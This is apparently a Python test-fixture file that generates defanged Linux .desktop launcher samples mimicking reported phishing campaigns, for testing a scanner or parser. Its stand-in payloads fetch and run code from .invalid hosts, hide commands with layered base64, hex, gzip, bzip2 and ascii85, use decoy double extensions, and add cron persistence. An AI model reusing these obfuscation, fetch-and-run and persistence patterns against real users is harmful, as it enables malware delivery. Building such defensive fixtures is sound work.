"""Harmless stand-ins for reported attack shapes.

Every payload starts with `exit 0`, uses the reserved `.invalid` domain or a
documentation IP address (RFC 2606 / RFC 5737), and has no real second stage.
They test the reader, not a victim. Shapes follow public write-ups of
campaigns against Indian Linux users in 2025 and 2026.
"""
import base64
import bz2
import gzip

STOP = "exit 0; "
FETCH = STOP + "curl -s http://stage.invalid/client.txt -o /tmp/.fixture; chmod +x /tmp/.fixture; /tmp/.fixture &"


def b64(s):
    return base64.b64encode(s if isinstance(s, bytes) else s.encode()).decode()


def launcher(command, name="Notice", icon="utilities-terminal", before="", after=""):
    return (f"{before}[Desktop Entry]\nType=Application\nName={name}\nIcon={icon}\n"
            f"Terminal=false\nExec={command}\n{after}").encode()


JUNK = "# iVBORw0KGgoAAAANSUhEUg\n" * 1500

ATTACKS = {
    "plain fetch and run": ("Meeting_Notice.pdf.desktop", launcher(f'bash -c "{FETCH}"', icon="application-pdf")),
    "base64 one layer": ("Order.desktop", launcher(f'bash -c "echo {b64(FETCH)} | base64 -d | bash"')),
    "base64, hex, base64": ("MoD_letter_update.desktop", launcher(
        f'bash -c "echo {b64(b64(FETCH).encode().hex())} | base64 -d | xxd -r -p | base64 -d | bash"', before=JUNK)),
    "gzip then base64": ("Circular.desktop", launcher(f'bash -c "echo {b64(gzip.compress(FETCH.encode()))} | base64 -d | gunzip | sh"')),
    "bzip2 then ascii85": ("Roster.desktop", launcher(
        "python3 -c \"import base64,bz2,os;os.system(bz2.decompress(base64.a85decode('<~"
        + base64.a85encode(bz2.compress(FETCH.encode())).decode().replace("\\", "\\\\") + "~>')))\"")),
    "split into variables": ("Leave_Policy.desktop", launcher(
        "bash -c 'a=" + b64(FETCH)[:40] + ";b=" + b64(FETCH)[40:90] + ";c=" + b64(FETCH)[90:] + ";echo $a$b$c|base64 -d|sh'")),
    "broken-up words": ("Advisory.desktop", launcher(
        'bash -c "' + STOP + 'cu""rl${IFS}http://stage.invalid/x${IFS}-o${IFS}/tmp/.x; ch""mod +x /tmp/.x"')),
    "hex escapes": ("Pay_Slip.xlsx.desktop", launcher(
        "bash -c \"$'" + "".join(f"\\\\x{c:02x}" for c in FETCH.encode()) + "'\"")),
    "decoy PDF with loader": ("CDS_Directive.desktop", launcher(
        'bash -c "' + STOP + 'wget -q http://192.0.2.10/a -O /tmp/.a; chmod 755 /tmp/.a; firefox --new-window http://files.invalid/order.pdf &"',
        icon="x-office-document")),
    "payload kept in comments": ("Tender.pdf.desktop", launcher(
        "bash -c \"" + STOP + "grep '^#P' '%k' | cut -c3- | base64 -d | bash\"", after="#P" + b64(FETCH) + "\n")),
    "installs a cron job": ("Training.desktop", launcher(
        'sh -c "' + STOP + 'wget http://stage.invalid/b -O $HOME/.config/.b; chmod +x $HOME/.config/.b; (crontab -l; echo \'* * * * * $HOME/.config/.b\') | crontab -"')),
    "marks itself trusted": ("Exam_Schedule.desktop", launcher(
        'bash -c "' + STOP + 'curl http://stage.invalid/c -o ~/.c; chmod +x ~/.c; gio set ~/Desktop/x.desktop metadata::trusted true"')),
    "decoy cloud link": ("Minutes.docx.desktop", launcher(
        'bash -c "' + STOP + 'xdg-open https://drive.invalid/file; curl -s http://stage.invalid/d | sh"')),
}
